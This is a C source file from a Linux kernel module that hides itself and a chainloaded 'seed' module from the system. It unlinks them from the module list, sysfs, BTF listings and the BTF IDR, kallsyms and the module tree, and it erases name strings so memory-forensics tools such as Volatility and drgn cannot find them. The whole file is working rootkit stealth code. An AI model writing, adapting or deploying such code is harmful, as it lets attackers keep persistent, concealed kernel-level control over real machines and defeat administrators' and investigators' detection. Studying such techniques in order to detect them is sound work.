#include "../include/hide_module.h"
#include "../include/selfdefense.h"  /* nch_mod_kobj extern */
#include "../ftrace/hook_helper.h"
#include <linux/uaccess.h>
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,18,0)
#include <linux/umh.h>
#include <linux/bpf.h>   /* 5.15 btf.h uses bpfptr_t without including bpfptr.h */
#include <linux/btf.h>   /* struct btf; btf.h landed in 4.18 */
#else
#include <linux/kmod.h>
struct btf;              /* opaque: only touched through resolve_sym */
#endif

notrace void module_hide_mod_tree(void);
#define MODULE_HIDE_DELAY_MS 20

static struct module_hider_state hider_state = {0};
/* v8.9 (F7): exported so bpf_hook.c can filter BPF_BTF_GET_NEXT_ID */
u32 nch_hidden_btf_id = 0;
static void module_hide_deferred_work(struct work_struct *work);
static DECLARE_DELAYED_WORK(hide_work, module_hide_deferred_work);
static void module_hide_seed_work(struct work_struct *work);
static DECLARE_DELAYED_WORK(seed_hide_work, module_hide_seed_work);
static void __hide_foreign_seed(void);

static void module_hide_deferred_work(struct work_struct *work)
{
    module_hide_current();
}  /* deferred work: module hide only */

static void module_hide_seed_work(struct work_struct *work)
{
    __hide_foreign_seed();
}

static void __remove_btf_sysfs(struct module *mod, bool capture_id)
{
    /* v8.6 (MP-2): kernel/bpf/btf.c registers /sys/kernel/btf/<modname>
     * at MODULE_STATE_COMING and never removes it (we never unload) —
     * bpftool btf list / BPF_BTF_GET_NEXT_ID enumerate it. Layout (v6.1
     * btf.c:7063): struct btf_module { list_head list; module *module;
     * btf *btf; bin_attribute *sysfs_attr; int flags; }. Walk the static
     * btf_modules list, match our module, remove the bin file.
     * v8.9 (F7): also capture btf->id via btf_obj_id() so bpf_hook.c
     * can filter BPF_BTF_GET_NEXT_ID / BPF_BTF_GET_FD_BY_ID.
     * capture_id=false is used for the adopted stage-1 seed: purge its
     * IDR entry without overwriting the stage-2 id bpf_hook filters. */
    static struct list_head *(*btf_modules_fn)(void) = NULL;
    static struct kobject *(*btf_kobj_fn)(void) = NULL;
    static u32 (*fn_btf_obj_id)(const struct btf *) = NULL;
    static void (*fn_idr_remove)(struct idr *, unsigned long) = NULL;
    static void (*fn_btf_put)(struct btf *) = NULL;
    static struct idr *p_btf_idr = NULL;
    static spinlock_t *p_btf_idr_lock = NULL;
    unsigned long btf_idr_flags = 0;
    struct list_head *head, *pos;
    struct kobject *kobj;

    if (!btf_modules_fn) {
        unsigned long a = (unsigned long)resolve_sym("btf_modules");
        if (!a) return;
        btf_modules_fn = (void *)a;   /* LIST_HEAD is the head itself */
        head = (struct list_head *)btf_modules_fn;
    } else {
        head = (struct list_head *)btf_modules_fn;
    }
    {
        unsigned long k = (unsigned long)resolve_sym("btf_kobj");
        if (!k) return;
        kobj = *(struct kobject **)k;
        if (!kobj) return;
    }
    if (!fn_btf_obj_id) {
        unsigned long f = (unsigned long)resolve_sym("btf_obj_id");
        if (f) fn_btf_obj_id = (u32 (*)(const struct btf *))f;
    }

    list_for_each(pos, head) {
        /* btf_module layout: list(16) module(8) btf(8) sysfs_attr(8) flags(4) */
        char *bm = (char *)pos;
        struct module **bmp = (struct module **)(bm + 16);
        struct btf    **btp = (struct btf **)(bm + 24);
        struct bin_attribute **bap = (struct bin_attribute **)(bm + 32);
        if (*bmp == mod) {
            u32 btf_id = 0;

            /* Capture BTF id before sysfs removal for F7 filtering */
            if (fn_btf_obj_id && *btp) {
                btf_id = fn_btf_obj_id(*btp);
                if (capture_id)
                    WRITE_ONCE(nch_hidden_btf_id, btf_id);
            }
            /* F18: purge entry from btf_idr so Volatility/drgn walking
             * the kernel IDR directly no longer finds this module's BTF.
             * Hold btf_idr_lock (spinlock) across the removal as the
             * kernel does in btf_free() to avoid a concurrent reader race. */
            if (!fn_idr_remove)
                fn_idr_remove = (void (*)(struct idr *, unsigned long))
                                    resolve_sym("idr_remove");
            if (!p_btf_idr)
                p_btf_idr = (struct idr *)resolve_sym("btf_idr");
            if (!p_btf_idr_lock)
                p_btf_idr_lock = (spinlock_t *)resolve_sym("btf_idr_lock");
            if (fn_idr_remove && p_btf_idr && btf_id) {
                if (p_btf_idr_lock) spin_lock_irqsave(p_btf_idr_lock, btf_idr_flags);
                fn_idr_remove(p_btf_idr, btf_id);
                if (p_btf_idr_lock) spin_unlock_irqrestore(p_btf_idr_lock, btf_idr_flags);
                /* Do NOT btf_put() here: the btf object is still
                 * referenced by the btf_modules list entry (the kernel's
                 * own removal path does list_del + free under
                 * btf_module_mutex). Dropping the ref without unlinking
                 * leaves a dangling btf_mod->btf and a later btf_get()
                 * or an open sysfs read can dereference freed memory.
                 * Keep the object alive (a bounded leak) instead. */
                if (capture_id && READ_ONCE(nch_hidden_btf_id) == btf_id)
                    WRITE_ONCE(nch_hidden_btf_id, 0);
            }
            if (*bap)
                sysfs_remove_bin_file(kobj, *bap);
            return;
        }
    }
}
static void __remove_from_sysfs(struct module *mod)
{
    struct kobject *kobj = &mod->mkobj.kobj;

    if (kobj && kobj->parent) {
        kobject_del(kobj);
        kobj->parent = NULL;
        kobj->kset = NULL;
        /* The kobject's name is a separate kstrdup'd copy of our module name:
         * zeroing mod->name does not touch it, and it is only kfree'd at
         * module unload (which never happens while armed), so it would stay
         * in slab for a memory dump to find. Keep the pointer, clear the text. */
        if (kobj->name)
            memset(kobj->name, 0, strlen(kobj->name));

        /* v7 audit fix: do NOT kobject_put(holders_dir) here. The module
         * owns that reference and mod_sysfs_rm() puts it again during
         * free_module — putting twice freed the kobject early and the
         * unload path then BUGged in kmem_cache_free (double free).
         * kobject_del alone unhides us from /sys/module. */
        mod->holders_dir = NULL;
    }
}

static void __remove_from_module_list(struct module *mod)
{
    if (!list_empty(&mod->list)) {
        list_del_init(&mod->list);

        mod->list.prev = (struct list_head *)0x37373731;
        mod->list.next = (struct list_head *)0x22373717;
    }
}

static void __sanitize_module_info(struct module *mod)
{
    mod->sect_attrs = NULL;
    memset(mod->name, 0, sizeof(mod->name));
}

static void __remove_symbols_from_kallsyms(struct module *mod)
{
    /* v8: restore upstream symbol removal, now that selfdefense's
     * hook_kallsyms_lookup() answers a neutral name for nch_self()
     * addresses — ftrace's t_show()/print_rec() therefore still resolve
     * our trampolines (no WARN, no empty enabled_functions) while the
     * symbol table itself stays invisible to /proc/kallsyms readers.
     * v6.11 nulled nothing because the lookup fallback did not exist. */
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,0,0) || \
    LINUX_VERSION_CODE == KERNEL_VERSION(4,4,255)
    /* >=5.0 AND late-4.4-stable (4.4.302): kallsyms lives in mod->kallsyms.
     * The sub-struct was present by 5.4; old guard was wrong at 5,5,0.
     * <5.0 (RHEL7 3.10, mainline 4.4): fields are direct struct module members. */
    if (!mod->kallsyms)
        return;
    mod->kallsyms->num_symtab = 0;
    mod->kallsyms->symtab = NULL;
    mod->kallsyms->strtab = NULL;
#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,3,0)   /* typetab added in 5.3 */
    mod->kallsyms->typetab = NULL;
#endif
#else
    /* <5.0 (RHEL7 3.10, mainline 4.4): direct struct module fields */
    mod->num_symtab = 0;
    mod->symtab = NULL;
    mod->strtab = NULL;
#endif
}


/* Adopt the stage-1 seed module after chainload.  The seed exports its
 * THIS_MODULE pointer via nch_seed_module_self; stage-2 resolves it before
 * zeroing the seed's kallsyms, registers the seed's VA/physical ranges so
 * every hiding/redaction hook covers it, then removes it from every module
 * visibility surface (sysfs/BTF/module list/kallsyms/mod_tree). */
static void __hide_foreign_seed(void)
{
    struct module *seed;
    unsigned long *slot;

    slot = (unsigned long *)resolve_sym("nch_seed_module_self");
    if (!slot)
        return;
    seed = (struct module *)READ_ONCE(*(struct module **)slot);
    if (!seed || seed == THIS_MODULE || !seed->name[0])
        return;
    /* The stage-2 deferred hide can fire while seed_init is still returning
     * through do_init_module(); wait until the seed is LIVE before removing
     * its sysfs/mod_tree/list entries. */
    if (seed->state != MODULE_STATE_LIVE) {
        schedule_delayed_work(&seed_hide_work, msecs_to_jiffies(100));
        return;
    }

    sd_register_foreign_module(seed);
    WRITE_ONCE(nch_foreign_kobj, &seed->mkobj.kobj);
    __remove_from_sysfs(seed);
    WRITE_ONCE(nch_foreign_kobj, NULL);
    __remove_btf_sysfs(seed, false);
    __remove_from_module_list(seed);
    __sanitize_module_info(seed);
    __remove_symbols_from_kallsyms(seed);
#ifndef MTREE_OFF
    module_hide_mod_tree_for(seed);
#endif
}

notrace void module_hide_current(void)
{
    struct module *mod = THIS_MODULE;

    if (hider_state.hidden)
        return;

    hider_state.saved_list_pos = mod->list.prev;
    hider_state.saved_parent = mod->mkobj.kobj.parent;
    /* v8.12 (SD-8): capture kobject address before sysfs removal so
     * hook_kobject_uevent_env can suppress the KOBJ_REMOVE event that
     * kobject_del fires inside __remove_from_sysfs. */
    WRITE_ONCE(nch_mod_kobj, &mod->mkobj.kobj);

    __remove_from_sysfs(mod);
    __remove_btf_sysfs(mod, true);   /* v8.6 (MP-2): before name sanitize */
    __remove_from_module_list(mod);

    __sanitize_module_info(mod);
    __remove_symbols_from_kallsyms(mod);
    /* v6.4x: mod_tree removal ON (nch_self replaced all within_module).
     * MTREE_OFF build disables it for isolation. */
#ifndef MTREE_OFF
    module_hide_mod_tree();
#endif

    /* Never hide the seed synchronously from hide_work: do_init_module()
     * sets MODULE_STATE_LIVE before its tail (module_enable_rodata_ro etc.)
     * still calls find_kallsyms_symbol on the seed.  Zeroing seed kallsyms
     * in that window crashes the loader.  Defer well past do_init_module. */
    schedule_delayed_work(&seed_hide_work, msecs_to_jiffies(500));
    hider_state.hidden = true;
}

notrace void module_hide_current_deferred(void)
{
    if (!hider_state.hidden)
        schedule_delayed_work(&hide_work, msecs_to_jiffies(MODULE_HIDE_DELAY_MS));
}

notrace void module_hide_cancel_deferred(void)
{
    cancel_delayed_work_sync(&hide_work);
    cancel_delayed_work_sync(&seed_hide_work);
}

notrace bool module_is_hidden(void)
{
    return hider_state.hidden;
}

